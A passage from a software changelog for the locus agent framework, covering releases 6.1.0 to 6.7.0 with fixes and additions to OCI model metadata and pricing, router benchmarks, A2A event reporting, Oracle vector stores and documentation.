  `OCIToolsNeedResponsesError`, which says to use `OCIResponsesModel`.

- **A run abandoned during a tool call is finalized without errors.** A host
  whose event loop has no async-generator hooks, such as a Temporal workflow
  evicted from its worker, can drop a run while it awaits a tool. The garbage
  collector then finalized the run's generators with no loop to await on, and
  Python reported "async generator ignored GeneratorExit" from
  `ConcurrentExecutor.execute_streaming` and "asynchronous generator is
  already running" from `Agent.run`. The executor now cancels its tasks and
  waits for them only on the loop that owns them, and `Agent.run` does not
  try to close a run that is still awaiting. Closing a stream on its own loop
  waits for the cancelled tasks as before.

## [6.7.0] - 2026-11-25

### Changed

- **An OCI Generative AI id is unpriced until you register its rate.** An
  `oci:<vendor>.<model>` id resolves the catalogue entry of the model it
  serves, and until now that brought the served model's list price with it:
  an agent on `oci:openai.gpt-5.5` reported a `cost_usd` at OpenAI's rate,
  and `max_cost_usd` stopped it against that figure. OCI bills at its own
  rates, which the catalogue does not carry, so the figure was an estimate
  wearing the look of a measurement. Through an OCI id the entry now carries
  the window and output cap only: `cost_usd` is `None`, and an agent built
  with `max_cost_usd` on an OCI id raises `ValueError` naming the fix. To keep
  the budget, register the rate you are billed under the full id first:
  `register_metadata(ModelMetadata(model_id="oci:openai.gpt-5.5", ...,
  input_price_per_mtok=..., output_price_per_mtok=...))`. A registered rate
  was already found first and keeps its prices; `openai:` ids and the other
  providers are unchanged.

### Added

- **A training split for a router classifier.** `benchmarks/router/train.json`
  holds 390 labelled prompts, 30 for each task type across the three
  difficulty levels and 72 of them traps, built like the routing corpus: a
  case states the frame its author intends and the label is the protocol the
  compiler selects for it. The corpus stays the held-out set.
  `locus.router.training.load_router_training_set` reads the split and refuses
  an unlabelled case, a repeated prompt, or a prompt that overlaps a held-out
  one. `RoutingProfile` is what a classifier is trained to emit (task type,
  difficulty, risk and needs, each from a closed vocabulary, never a protocol
  id), and `RoutingProfile.to_frame()` gives the frame the compiler resolves.
  `training_examples` pairs each prompt with its profile, and
  `scripts/router_training_set.py` checks the split and writes the rows as
  JSON lines, with the level an outcome measurement found when one is passed.

### Documentation

- **The documentation reads in short paragraphs.** A formatting pass over the
  docs pages: prose that ran past a screen became short paragraphs, lists and
  tables, with every fact, snippet and link kept. Nothing was added or removed.
  The docs tests now fail on a prose paragraph over 90 words, so a page cannot
  drift back; the one summary written as a single paragraph on purpose is
  named in the test.

## [6.6.2] - 2026-11-25

### Fixed

- **An empty synthesis is a failed dispatch.** `SynthesizedPipelineRunnable`
  returned a `RunnableResult` with empty `text` when the synthesis agent
  replied with nothing, so `Router.dispatch` reported a successful run with
  nothing to show while the findings sat on `raw.outputs`. It now raises
  `ProtocolExecutionError`, as a pipeline that produced no finding already
  did, and the dispatcher publishes it as `router.runnable.failed`.
- **The catalogue's Meta and Cohere output caps are what the service enforces.**
  The OCI model pages say on-demand serving stops a Meta or Cohere reply at
  4,000 tokens, and the catalogue carried that figure. Measured against the
  service, Llama 3.3 70B produced 6,000 tokens and Llama 4 Scout 8,000 when
  asked, and the OpenAI-compatible endpoint names each Meta model's model
  length as its limit (131,072, 524,288 and 196,608 for Llama 3.3 70B, Llama 4
  Maverick and Scout), while the Cohere Command A models refuse `maxTokens`
  above 4,096. Those entries now carry the measured figures, so an agent on
  them no longer reserves a 4,000-token reply it does not need to. Models not
  served on-demand in the regions measured keep the documented figures.

### Documentation

- **Notebook 81, the router benchmark.** A runnable walk through the routing
  corpus on an eleven-case sample: two classifiers through the router's front
  seam (the corpus's own frame as the ceiling, and a rule that reads the
  first verb and falls for the traps), the pass rate per tag and the gate
  that names the regressed cases, with no model; then, on a live model, the
  typed router against the free-form baseline and difficulty measured from
  outcomes.

## [6.6.1] - 2026-11-24

### Added

- **The model catalogue covers the chat models OCI Generative AI serves.**
  `locus.models.metadata` seeds the rest of the OpenAI line OCI offers
  (`gpt-4.1-nano`, the search previews, `gpt-5-codex`, `gpt-5-nano`, the
  `gpt-5.1` chat and codex variants, `gpt-5.2` and its chat, codex and pro
  variants, `gpt-5.3-codex`, `gpt-5.4` with mini, nano and pro, `gpt-5.5-pro`,
  `o3-mini`, the two audio models, `gpt-oss-120b` and `gpt-oss-20b`) with the
  windows, output caps and list prices OpenAI publishes, prices `gpt-5`,
  `gpt-5-mini`, `gpt-5.1`, `o1`, `o3` and `o4-mini`, and adds Cohere Command A
  Reasoning and Vision, Llama 3.1 405B, Llama 4 Scout, Gemini 2.5 Flash-Lite
  and Grok 4.7, 4.6, 4.3 and 4.20 with the windows the OCI model pages state.
  An agent on any of them through `oci:<vendor>.<model>` counts tokens
  against the real window, and `max_cost_usd` prices the OpenAI ones.

### Fixed

- **`register_metadata` stores an entry under the key lookup uses.** A
  record registered under a prefixed id (`oci:openai.gpt-5.5`, the recipe
  the observability page gives for pricing an OCI-served model at OCI's
  rate) was never found: `metadata_for` strips the provider prefix before
  it searches, so the registered key did not match and the built-in record
  of the model the id serves answered instead. The prefix is now stripped at
  registration too, so the entry is found under every spelling of the id
  and wins over the built-in record; an unknown prefix stays part of the
  slug.
- **`specialist_fanout` and `handoff_chain` answer the request.** Each agent
  of these two router protocols has one tool. The fan-out gave every
  specialist the whole request and joined their outputs, so an answer held a
  metric reading next to another specialist's statement that the reading was
  unavailable; the chain returned its last link's output. Both now end with a
  synthesis step: a tool-less agent reads the request and every agent's
  finding and writes the answer (`SynthesizedPipelineRunnable`; the findings
  stay on `raw.outputs`). A fan-out specialist is given its own part of the
  request and reports what its tool returned. Each shape makes one more
  model call (#634).

### Documentation

- The observability page's paragraph on `cost_usd` said an OCI id had no
  entry and no price until registered; OCI ids have resolved the served
  model's entry since the catalogue learned them, and the OpenAI line
  carries list prices. It now says which OCI-served models are priced,
  which carry only a window, and how a registered rate takes precedence.

## [6.6.0] - 2026-11-24

### Added

- **Difficulty measured from outcomes for the router corpus.**
  `locus.router.difficulty` answers every labelled prompt in one reply, with
  no tools, on two or more models given cheapest first, and has a judge grade
  each answer against one rubric (`ANSWER_RUBRIC`, or a case's own
  `answer_rubric`). `measure_difficulty` reads the level from the tier
  reports: `low` when the cheapest tier's reply passes, `medium` when only a
  stronger one's does, `high` when none does, `not_measured` when a tier was
  not graded and no other settled it. `confusion_table` sets the intended
  level against the measured one, with the traps on their own row, and
  `disagreements` lists the cases where they differ.
  `scripts/router_difficulty.py` runs it and writes the measurement as JSON
  (#342).
- **The structured shape as a difficulty tier.** `scripts/router_difficulty.py
  --shape <model>` runs each prompt no single reply passed on the protocol
  its label names, as the last tier, so `medium` (a stronger reply or the
  shape completes it) separates from `high` (nothing does).
  `locus.router.difficulty` gains `ShapeAgent`, which dispatches under the
  frame the corpus states; `IntendedFrameClassifier`, that frame as a
  `RequestClassifier` and the ceiling of the selection benchmark;
  `working_capabilities`, the corpus's three capabilities as tools over one
  fixed set of articles, metric readings and alerts; and `shape_rubric`,
  which gives the judge that data. A request the policy gate holds for
  approval is answered as not executed (#342).
- **The model catalogue knows the GPT-5.6 and GPT-6 generations.**
  `locus.models.metadata` seeds `gpt-5.6-luna`, `gpt-5.6-sol`,
  `gpt-5.6-terra`, `gpt-6-astra`, `gpt-6-sol`, `gpt-6-luna`, `gpt-6.1-sol`,
  `gpt-6.1-terra`, `gpt-6.2-astra` and `gpt-6.2-sol` with the 1,050,000-token
  window, the 128,000-token output cap and the standard-tier list prices
  OpenAI publishes, so an agent on one of them through OCI Generative AI
  (`oci:openai.<slug>`) counts tokens against the real window instead of
  keeping a message window, and `max_cost_usd` can price it.

### Changed

- **The router benchmark corpus is 180 labelled prompts with 26 traps.**
  `benchmarks/router/cases.json` grows from 46 labelled prompts and two
  traps to the size the router's benchmark target names, 198 cases with the
  eighteen adversarial ones: thirteen or fourteen prompts for each of the
  thirteen goals, and traps for the nine goals whose canonical shape is not
  the low-cost one. Every labelled case now states the frame its author
  intends (`expected_complexity` and `expected_risk` beside `expected_goal`
  in its metadata) and carries a `difficulty:low`, `difficulty:medium` or
  `difficulty:high` tag; the label is the protocol the compiler selects for
  that frame, which a unit test checks. `load_router_corpus` requires the
  difficulty tag on a labelled case and low difficulty on a trap, and
  `tag_table` prints a row per difficulty. A report on the earlier corpus
  has another fingerprint, so a diff across the two is refused (#342).

### Fixed

- **`agent.tokens.used` is published.** The constant was declared and
  documented as never emitted: the bridge mapped it only from
  `ModelCompleteEvent`, which the agent loop never yields, so the online
  evaluator's token total and every cost subscriber on the bus read zero. The
  bridge now publishes it once per run from the terminate event's cumulative
  usage (`prompt_tokens`, `completion_tokens`, `total_tokens`,
  `scope="run"`) when the provider metered the run; the per-call shape
  carries `scope="call"`. An unmetered run still publishes no counts.
- **The OCI chat transports answer the endpoint's refusal of function tools
  under reasoning.** The chat endpoint rejects a request that carries function
  tools for a gpt-5.6 or gpt-6 model unless `reasoning_effort` is `none`
  (`400 Function tools with reasoning_effort are not supported … set
  reasoning_effort to 'none'`). `OCIModel` and `OCIChatCompletionsModel` now do
  what the message asks: the request is sent again with `none`, the instance
  keeps sending `none` with tools, and a warning is logged once. An agent
  on one of those models through the `oci:` prefix completes its tool calls
  instead of failing on its first turn. Pass `reasoning_effort="none"` at
  construction to skip the first attempt, or use `OCIResponsesModel` to keep
  reasoning together with tools.
- **A fan-out whose every specialist failed is a failed dispatch.**
  `PipelineRunnable` returned a `RunnableResult` with empty `text` when every
  agent of a `specialist_fanout` (or of any pipeline) raised, so
  `Router.dispatch` reported a successful run with nothing to show and the
  per-agent errors stayed inside `raw.error`. It now raises
  `ProtocolExecutionError` carrying those errors, which the dispatcher
  publishes as `router.runnable.failed`; a partial failure still returns the
  text the surviving agents produced.

## [6.5.2] - 2026-11-24

### Fixed

- **A branch that reaches `END` no longer ends the whole graph.** `StateGraph`
  stopped the run as soon as any branch routed to `END`, so in a fan-out where
  one branch finished early the other branches' remaining nodes never ran and
  the result still reported success. `END` is now a sink: a branch that
  reaches it is done, and the run continues while any other branch has a node
  pending, in parallel and sequential mode alike.

## [6.5.1] - 2026-11-24

### Changed

- **The secret scan runs gitleaks 8.30.1.** The CI pin moves from 8.21.2
  (October 2024) to the current release, which adds and tightens detection
  rules. One of them reads the invalid-`auth_type` case in
  `tests/unit/test_decision.py` as a credential and reports the keyword
  argument name that follows it; that token is allowlisted in
  `.gitleaks.toml`, and the full history scans clean with both versions.

### Fixed

- **A2A gRPC requests publish `a2a.task.received` and `a2a.task.completed`.**
  The gRPC binding served a call with `a2a.task.processing` and nothing
  around it. Unary and streaming calls now publish the bracket the JSON-RPC
  and HTTP+JSON bindings publish: `received` with the A2A 1.0 operation name
  and a null `rpc_id`; `completed` with `success`, `duration_ms` and, on a
  protocol or internal error, `error_code`. A stream completes when its
  generator ends, also when the client cancels. The events land on the run
  that was bound when the gRPC server started (#618).
- **The A2A gRPC client cancels a stream its consumer stops reading.** A
  consumer that closed `stream()` before the last frame left the call open
  and the server producing frames for nobody; the call is now cancelled when
  the iterator is closed.
- **`OCIModel` resolves its model metadata.** The OCI SDK transport names its
  model in `config.model_id`, which `locus.models.metadata.model_id_of` did
  not read, so an agent on `OCIModel` logged "No context window known for
  model '<unnamed>'", kept a message window instead of counting tokens, and
  had no prices for `max_cost_usd`. The id now resolves, and with it the
  context window and prices of the model.

## [6.5.0] - 2026-11-24

### Added

- **`multiagent.graph.node.routed`.** A `StateGraph` run publishes one event
  for every dynamic routing decision: a conditional edge that resolved, or a
  node that returned a `Command` with `goto`. The payload is `graph_id`,
  `node_id` (the node the decision leaves), `targets` (the node ids the run
  goes to next, the end marker included), `iteration` and `source`
  (`"conditional_edge"` or `"command"`). Regular edges are static and emit
  nothing (#569, after the proposal in #600 by krisnaparahita).
- **`a2a.task.processing`.** The A2A server publishes it each time a task
  turns `working`, with `task_id`, `context_id` and `resumed`; a task that
  paused on an interrupt and was resumed reports a second one with
  `resumed` true. It is the first event on the stream that names the task,
  and it is published before a cancelled or failed task reaches its terminal
  status (#570, after the proposal in #601 by krisnaparahita).
- **`rag.embedding.generated`, `rag.store.search` and `rag.store.upsert`.**
  `RAGRetriever` reports every embedder call (`embedder_type`, `count`,
  `dimension`, `purpose`), the store search of a query (`store_type`,
  `limit`, `hit_count`, `hybrid`) and every write to the store (`store_type`,
  `doc_id`, `chunk_count`), from `retrieve()` and from each ingest path:
  `add_document()`, `add_file()`, `add_image()`, `add_audio()` and
  `add_pdf()`. No text content is on any of them. With these five, every
  `EV_*` constant in `locus.observability.emit` has an emit site (#571, after
  the proposal in #607 by krisnaparahita).
- **`SqliteReportStore`.** `locus.evaluation` gains a report store on one
  SQLite database file: a local history of evaluation reports that a query
  can read without a server. One table holds a row per report, the report as
  JSON with its headline figures in columns, indexed on suite and on
  timestamp. `report_store("sqlite:///var/lib/locus/evals.db")` opens it
  (what follows `sqlite://` is the file's path), so `locus eval run --store`
  and `locus eval trend` take it. It follows the file store: generated
  32-hex ids, a blank id refused, newest first, the suite and fingerprint
  filters; putting a report under an id the store already holds replaces it.
  Each call uses its own connection, so threads and processes can write to
  one file (#539, after the proposal in #599 by drawliin).
- **`UnknownProviderError`.** `get_model` and `get_checkpointer` raise a
  typed error for a provider that is not registered and, for `get_model`, a
  model string without a `provider:` prefix, where they raised a bare
  `ValueError`. It is a `ConfigError` with `kind` `unknown_provider`, carries
  `provider` (`None` when the string named none) and `available`, and is
  still a `ValueError`, so existing handlers keep working; the messages are
  unchanged (#491, after the proposal in #505 by mss06s).

### Changed

- **The secret scan names what it found.** The gitleaks step in CI runs with
  `--verbose` next to `--redact`, so a failing run prints the rule id, file,
  line and commit of each finding while the matched value stays masked; the
  log used to say only `leaks found: N` (#543, after the proposal in #598 by
  drawliin).
- **The Temporal dev-server download no longer fails the unit suite.** The
  `env` fixture of `tests/unit/test_temporal_durable.py` retries
  `start_local()` once and then skips the module with the reason, and reads
  `LOCUS_TEMPORAL_DEV_SERVER_DIR` for the directory the binary is kept in; CI
  caches that directory per `temporalio` version, so a warm run starts the
  server without a download (#538).
- **One short ttl for the live PostgreSQL checkpointer suites.**
  `POSTGRES_SHORT_TTL` in `tests/integration/conftest.py` replaces the two
  literals the time-travel and at-rest suites carried for the same reason
  (the first save on a fresh table stamps the expiry before it runs the
  DDL); the conformance suite keeps its fast default for in-memory stores
  (#542).
- **Router benchmark corpus: at least three labelled cases per goal.**
  `benchmarks/router/cases.json` gains one `build`, two `modify` and one
  `monitor` case (64 cases, 46 labelled), and a unit test holds the floor,
  so no per-goal row of the benchmark table rests on one or two prompts
  (#540).

### Fixed

- **The A2A HTTP+JSON binding publishes `a2a.task.received` and
  `a2a.task.completed`.** Requests served on the HTTP+JSON routes
  (`POST /message:send`, `POST /message:stream`, `GET /tasks/{id}` and the
  rest) ran without the bracket the JSON-RPC binding publishes, so a
  subscriber saw `a2a.task.processing` for them and nothing around it. Each
  route now emits `received` with the A2A 1.0 operation name and a null
  `rpc_id`, and `completed` with `success`, `duration_ms` and the
  `error_code` of a protocol or internal error; a streaming route publishes
  `completed` after its last frame.
- **`emit_custom` names the node it runs in.** A `CUSTOM` stream event
  emitted from a node body without `node_id` carried `node_id=None`, so a
  consumer of `StateGraph.stream()` could not tell which node reported the
  progress. The event now carries the id of the emitting node; an explicit
  `node_id=` still wins.
- `scripts/notebook_output.py` runs the notebooks with the mock provider
  named outright. It relied on no provider being set, so on a machine whose
  home directory holds a usable OCI profile the check sent every notebook
  to a live model.
- **`SummarizingManager.apply()` calls a synchronous `summarize_fn`.** The
  synchronous path skipped any `summarize_fn` and wrote the placeholder
  "Conversation with N messages summarized." as the summary, so a thread
  compacted through `apply()` with a model-backed summariser kept one line
  in place of its history. A plain function is now called with the messages
  to summarise, on `apply()` and on `async_apply()`. An `async def` one
  cannot be awaited by `apply()`: it still gets the placeholder, and a
  `LocusWarning` naming `async_apply()` says so once per manager (#583,
  after the proposal in #597 by aman-code-io).
- Three notebooks behaved differently on a live model than their pages
  describe. Notebook 01 called `cohere.command-r-plus-08-2024` on the SDK
  transport, which on-demand serving no longer offers, so that section
  printed a 404; it now calls `cohere.command-a-03-2025`, and its decision
  table sizes its columns to their content. Notebook 07's nested-schema
  prompt names the top-level keys, so the model's JSON validates as
  `Customer` instead of arriving wrapped. Notebook 09's validation-hook
  agent is told to report the value the tool returns, so the reply shows
  the clamped result (200) rather than arithmetic on the unclamped request.

### Documentation

- Fifteen more notebook pages show what a run prints: pages 01, 02, 04–07,
  09, 11–14 and 16–19 gain an `## Output` section captured from a live-model
  run and trimmed by hand, since these notebooks show little under the mock
  model or print wall-clock timings; a docs test holds every Output section
  to the page shape and to carrying nothing that names an account or a
  machine (#544, #545).

## [6.4.0] - 2026-11-23

### Added

- **`reasoning_effort` on the OCI chat transports.** `OCIModel(reasoning_effort=...)`
  (and the same kwarg on `complete()` / `stream()`, which wins for that call)
  sets `reasoning_effort` on the `GenericChatRequest`, upper-cased for the
  OCI SDK enum; `OCIChatCompletionsModel(reasoning_effort=...)` folds it into
  `extra_body`. Unset sends nothing, as before. The gpt-6 family rejects
  function tools on the chat endpoint unless the effort is `"none"`, so an
  agent with tools on `openai.gpt-6-*` over either transport now has a switch
  instead of a 400; a model that does not accept `"none"` (`openai.gpt-6.2-sol`)
  still needs `OCIResponsesModel` for tools (#609).

### Documentation

- The decision page no longer presents the Decisions API on OCI Generative AI
  as generally available: the endpoint is served to tenancies enabled for it,
  while the OpenAI path works with any OpenAI API key (#602).

## [6.3.0] - 2026-11-23

### Added

- **Skills placed where a prompt cache can reuse the conversation.**
  `SkillsPlugin(placement="after_prompt")` sends the active skills (and the
  catalog) right after the run's latest user message instead of right after
  the system prompt, as the memory manager places its block. Skills routed per
  run otherwise change the start of every request, so a provider's prefix
  cache serves none of the conversation. The default, `"after_system"`, is
  unchanged.

- **A command-line reference.** `docs/how-to/command-line.md` documents the
  `locus` command; its table of subcommands and actions is rendered at docs
  build time from `locus.cli.build_parser()` through `{{ locus_cli_reference }}`,
  so it follows the command. `tests/docs/test_error_hierarchy_diagram.py` keeps
  the errors page's hierarchy diagram equal to the classes and `kind` values in
  `locus.core.errors`, with subclasses defined elsewhere named in the prose.

## [6.2.1] - 2026-11-20

### Documentation

- **An install-extras reference.** `docs/how-to/install-extras.md` lists
  every pip extra `pyproject.toml` defines, grouped by what it enables, with
  the packages each one adds; the quickstart and the provider guide link to
  it. A docs test keeps the page in step with `pyproject.toml`: every extra
  has a row, every row names an extra that exists, and the packages a row
  lists are that extra's own dependencies.

### Fixed

- **The errors page names `ToolCallIntegrityError`.** The hierarchy diagram
  covers every class in `locus.core.errors`; the one subclass defined
  elsewhere, `ToolCallIntegrityError` in `locus.tools.integrity`, is now
  named with its inherited `tool_error` kind.

- **`research.completed` is published when a research run fails inside a
  node.** The execute, causal-inference, summarize, grounding and regenerate
  nodes publish it with `grounded: false`, `error` (the exception's class
  name), `score` as the state holds it and the replan and regeneration
  counters before re-raising, so a subscriber no longer infers a failed run's
  end from the stream closing. The healthy path from the grounding router is
  unchanged (#591).

## [6.2.0] - 2026-11-20

### Added

- **`research.completed` closes every research run.** The grounding router
  of `create_research_workflow` publishes it on both of its exits to `END`,
  with `score`, `threshold`, `grounded` (`False` when the replan and
  regeneration budgets ran out), `replan` and `regeneration`, so a subscriber
  no longer infers the end of a run from the stream closing. A unit test now
  parses every module under `locus` and fails when an `EV_*` constant in
  `locus.observability.emit` has no emit site; the five constants that still
  have none are listed in the test and on the SSE events page (#536, after
  the proposal in #556 by ishtiaq-ahmed-dev).
- **`scripts/check_diagrams.py`.** The diagrams README pointed at a
  `render_check.py` that was never in the repository. The checker covers
  what needs no browser: well-formed XML, no presentation attributes, only
  classes that a `.tl-dia` rule in `locus.css` styles, and the `role`,
  `aria-labelledby`, title and description markup; `tests/docs` runs it over
  every diagram, so a diagram that breaks a rule fails CI (#537, after the
  proposal in #558 by ishtiaq-ahmed-dev).

### Changed

- **Integration tests run under a 300-second budget.** `pytest-timeout`
  joins the `dev` extras and `tests/integration/conftest.py` marks every
  integration test with the budget unless the run passes `--timeout`, sets
  `PYTEST_TIMEOUT` or an ini `timeout`, or the test carries its own
  `@pytest.mark.timeout`; a provider that never answers or a database that
  never connects fails its test with the plugin's message instead of holding
  the job. Unit tests carry no budget (#541, after the proposal in #557 by
  ishtiaq-ahmed-dev).
- **Memory managers emit through the event constants.**
  `memory.manager.injected` and `memory.manager.extracted` were published as
  string literals; they now go through `EV_MEMORY_MANAGER_INJECTED` and
  `EV_MEMORY_MANAGER_EXTRACTED`, so the name and the constant cannot drift
  apart (#536).

### Deprecated

- **`EV_MEMORY_CONVERSATION_ADDED` (`memory.conversation.added`).** The
  constant in `locus.observability.emit` was declared and never emitted:
  conversation managers apply a policy to the messages the agent already
  holds, nothing adds to a conversation outside the agent loop, and the
  agent's own events show every turn. Importing the name still returns the
  string, with a `LocusDeprecationWarning`; it is removed in 7.0.0 and
  nothing replaces it, since no subscriber ever received it (#572).

### Fixed

- **The SSE catalogue's payload keys match the code, and a docs test keeps
  it so.** `composition.loop.terminated` sends `iterations` and
  `duration_ms` (the row said `iterations_run`), and
  `memory.checkpoint.saved` carries `interrupted_node` and a
  `graph_interrupt_before` trigger when a graph pauses before a node.
  `tests/docs/test_sse_catalogue_keys.py` now reads every payload row in
  `docs/concepts/sse-events.md` and the `emit()` calls under `src/locus`, and
  fails when a documented key is never sent or a sent key is not documented.
- **Closing the flat `/a2a/stream` response early no longer raises.** The
  legacy stream yielded its `data: [DONE]` terminator from a `finally`
  block, so a generator closed before its end (a client that disconnected,
  and the explicit close added in #581) hit a `yield` while handling
  `GeneratorExit` and raised `RuntimeError: async generator ignored
  GeneratorExit`. The terminator now follows the stream's own end only; an
  early close still publishes `a2a.task.completed` with `success: false`.
- **A2A client streams and the synchronous compactor publish their events.**
  The `stream()` methods of the JSON-RPC, HTTP+JSON and gRPC client
  transports and the client's pre-1.0 `message/stream` path emitted no
  `a2a.client.*` events at all, so a streamed call was invisible to a
  subscriber while its one-shot twin was bracketed. Each now emits
  `a2a.client.send` before the request and `a2a.client.received` when the
  stream ends, however it ends: with `status_code`, `duration_ms`, `frames`
  (the frames yielded) and `error` on a failure in transit, an error status
  or a gRPC status. `SummarizingManager.apply()` now publishes the same
  `memory.compactor.triggered` / `completed` pair as `async_apply`, through
  `emit_sync`, with `success` false and `error` when the summariser raises.
- **A2A client calls close their event bracket when they fail, and the flat
  `/a2a/invoke` and `/a2a/stream` routes have one.** The JSON-RPC, HTTP+JSON
  and gRPC client transports, and the client's pre-1.0 path, emitted
  `a2a.client.received` only for a response they could parse; a connection
  error, a timeout, an HTTP error status or a gRPC status left
  `a2a.client.send` without its partner. `received` now follows every call,
  with `status_code` null when nothing arrived (the gRPC status on gRPC)
  and `error` naming the failure, and the gRPC binding reports
  `duration_ms` like the HTTP bindings. The two backwards-compatible routes
  emitted no `a2a.task.*` events at all; they now emit `received` and
  `completed` like the JSON-RPC methods, with `a2a/invoke` and `a2a/stream`
  as the `method`.
- **Every `started` event has its `completed` on failure too.** A
  sequential pipeline stage, a loop iteration, the research workflow's
  execute and regenerate nodes, the summarising compactor and
  `RAGRetriever.retrieve()` emitted their `completed` event only when the
  work in between returned, so an agent, summariser, embedder or store that
  raised left the bracket open and a subscriber could not tell a failed
  step from one still running. Each now publishes `completed` with
  `success: false` and `error` (the exception's type name) before the
  exception reaches the caller, and carries `success: true` on the normal
  path. The catalogue rows for `composition.fanout.completed`
  (`agents_succeeded`, `agents_failed`), `composition.loop.iteration.*`
  (`max_loops`, `condition_met`) and `rag.query.completed`
  (`reranker_type`) now name the keys the code sends.
- **Streaming A2A requests now close their event bracket.** `message/stream`
  and the v1 `SendStreamingMessage` / `SubscribeToTask` methods emitted
  `a2a.task.received` and never `a2a.task.completed`, because the JSON-RPC
  dispatcher returned the SSE response before its completion emit; a
  subscriber could not tell a streaming request that finished from one still
  running. The stream now publishes `a2a.task.completed` when its generator
  ends, with the same payload as the non-streaming path (`method`, `success`,
  `error_code` on a protocol or internal error, `duration_ms` measured from
  the request's arrival); a client that leaves mid-stream gets
  `success: false` without an error code, and an agent failure inside the
  stream, which the client receives as a final `failed` status update,
  counts as a served request (#575).
- **`codex-on-locus.svg` is well-formed XML.** A `--` inside its comment
  made XML parsers reject the file while browsers rendered it inline
  regardless; found by the new diagram checker (#537).

- **A structured turn on OCI Llama models streams its answer instead of
  nothing.** `meta.llama-3.3-70b-instruct` behind `/openai/v1` answers a
  `json_schema` `response_format` without streaming it: the stream carries an
  empty delta and ends with `finish_reason: "tool_calls"` and no tool call,
  so `StructuredStream` produced no partial and no final while the same
  request without `stream` returned the JSON. `OCIChatCompletionsModel.stream()`
  now answers such a turn once without streaming and yields the content as
  one chunk, followed by that completion's usage and stop reason; a turn that
  streamed anything, or carried no `response_format`, is untouched (#585).

## [6.1.1] - 2026-11-19

### Fixed

- **The Oracle `Sync*` wrappers no longer leave a database session behind
  on every call.** `run_sync`, which every synchronous twin
  (`OracleSyncBackend`, `OracleSyncStore`, `OracleSyncVectorStore`,
  `OracleSyncInDBEmbeddings` and the rest) drives its async class through,
  started a fresh event loop per call, so the per-loop connection pool was
  rebuilt on each call, the previous pool's sessions stayed open on the
  database, and `close()` failed on a pool whose loop was gone. Every call
  now runs on one event loop that stays up for the process, in a copy of
  the caller's `contextvars` context; the pool is built once, reused by
  every call and closed by `close()`.
- **`OracleVectorStore` works on a database without a vector memory pool.**
  The default `HNSW` index lives in the database's vector memory pool, and
  Oracle Database Free sets `vector_memory_size` to 0 as installed, so the
  first use of the store failed with a bare `ORA-51962` after the table was
  already created, and every later instance searched that table without an
  index and without a word. The store now says what happened and continues
  with an exact scan, as `index_type="NONE"` does, with a `LocusWarning`
  that names `index_type="IVF"` for an on-disk index; an explicit
  `build_index()` raises `VectorStoreError` with the same guidance.
- **`OracleVectorStore` hybrid search finds the rows written after the text
  index and keeps the rows the text index misses.** `ensure_text_index()`
  created the `CTXSYS.CONTEXT` index with manual synchronisation, so a
  document added after the index existed was invisible to
  `hybrid_search(use_text_index=True)` until someone ran
  `CTX_DDL.SYNC_INDEX`; the index is now created with `SYNC (ON COMMIT)`
  (rebuild an existing one with `ensure_text_index(drop_existing=True)`).
  The text leg also filtered on `CONTAINS()`, so a semantic match with no
  query term in it was dropped and `alpha=1.0` was not vector search; the
  lexical score now comes from a left-joined `SCORE()` subquery and an
  unmatched row scores 0 on that leg. The query text is sent as
  `{term} ACCUM {term}` instead of raw Oracle Text syntax, so hyphens,
  operators and reserved words in a natural-language query no longer make
  it empty or invalid. The [Oracle Database 26ai](docs/concepts/oracle-26ai.md)
  page shows the path, and the [RAG](docs/concepts/rag.md) page says that
  the embedder is independent of a store's lexical leg.
- **`OracleVectorStore` reads rows back on a database with the default
  string limit.** `get()`, `search()` and `hybrid_search()` fetched the
  vector as `VECTOR_SERIALIZE(...)`, a `VARCHAR2` that overflows 4000 bytes
  at 1024 dimensions and above, so every read failed with `ORA-51810` on a
  database with `MAX_STRING_SIZE = STANDARD` (Oracle Database Free and most
  on-premises installations; Autonomous Database defaults to `EXTENDED`).
  The vector column is now fetched natively, as python-oracledb returns it.
- **Offline notebook runs no longer open with a context-window notice.**
  The example `MockModel` in `examples/config.py` now reports a context
  window, so an `Agent` built on it keeps a token window instead of logging
  that it fell back to a message window (PR #555).
- **The research workflow accepts a `provider:model` string at every node.**
  `create_research_workflow(model="oci:openai.gpt-4.1", ...)` ran the plan,
  execute and summarize nodes and then failed at the grounding node with
  `'str' object has no attribute 'complete'`: every other node handed the
  value to `Agent`, which resolves a string, while `make_grounding_eval_node`
  passed it straight to `GroundingEvaluator.evaluate_with_llm`. The grounding
  node now resolves a string through `get_model()` once, when the workflow is
  built, so `model`, `summarization_model` and `grounding_model` all take a
  string or a model object (#563).
- **An event emitted from sync code in the closing turn of a stream now
  reaches live subscribers.** `emit_sync` cannot await the bus, so it
  schedules the publish as a task (or hops it to the owner loop from a
  worker thread); a consumer that called `close_stream` in the same loop
  turn, as a graph router or a sync `@tool` site allows, found the event in
  the history but never on its live subscription. The bus now remembers the
  publishes `emit_sync` schedules per run (`EventBus.track_publish`), and
  `close_stream` lets a run's land before it signals the end; `stats()`
  reports them as `pending_publishes`.

## [6.1.0] - 2026-11-19

### Added

- **The OpenAI Decisions API as a decision provider, on OCI and OpenAI.**
  `DecisionsAPIDecider` (`locus.decision`) answers every field of an input
  in one `POST /decisions` request (up to 400 questions): a `YesNo` is a
  `predicate`, a `Choice` a `choice`, a `Score` a `score` with 2 to 10
  levels, and each answer's probabilities are read into the same `Answer`
  `LogprobDecider` produces, so `DecisionAdvisor`, the thresholds and the
  tenant router do not change. `DecisionsAPIDecider.on_oci()` signs with OCI
  IAM (profile or principal, refreshed like the `oci:` chat transport) and
  sends the compartment as `opc-compartment-id` for `openai.gpt-6-luna` on
  `/openai/v1/decisions`; `DecisionsAPIDecider(api_key=...)` reaches
  `gpt-6-luna` at OpenAI. The endpoint's per-answer `confidence` and token
  `usage` land in `Decision.meta`; a refusal is a `DecisionError` (#546).
  The OCI signing helpers the chat transport used privately are public now
  (`build_oci_signer`, `build_oci_request_auth`, `resolve_oci_compartment`,
  `PRINCIPAL_AUTH_TYPES` in `locus.models.providers.oci.openai_compat`), and
  the compartment default reads `LOCUS_OCI_COMPARTMENT` before
  `OCI_COMPARTMENT`, as the profile default reads `LOCUS_OCI_PROFILE`.
- **TLS-only Autonomous Database connections, and a `config_dir` of their
  own.** Every Oracle backend — `OracleBackend` behind
  `oracle_checkpointer()`, `OracleCheckpointSaver`, `OracleStore`,
  `OracleVectorStore`, `OracleADBLoader`, `OracleInDBChunker`,
  `OracleInDBEmbeddings`, `OracleApprovals`, `OracleAuditTrail`,
  `OracleReportStore` and the sync twins — takes an optional `config_dir`, the
  directory holding `tnsnames.ora`, and passes `wallet_location` to python-
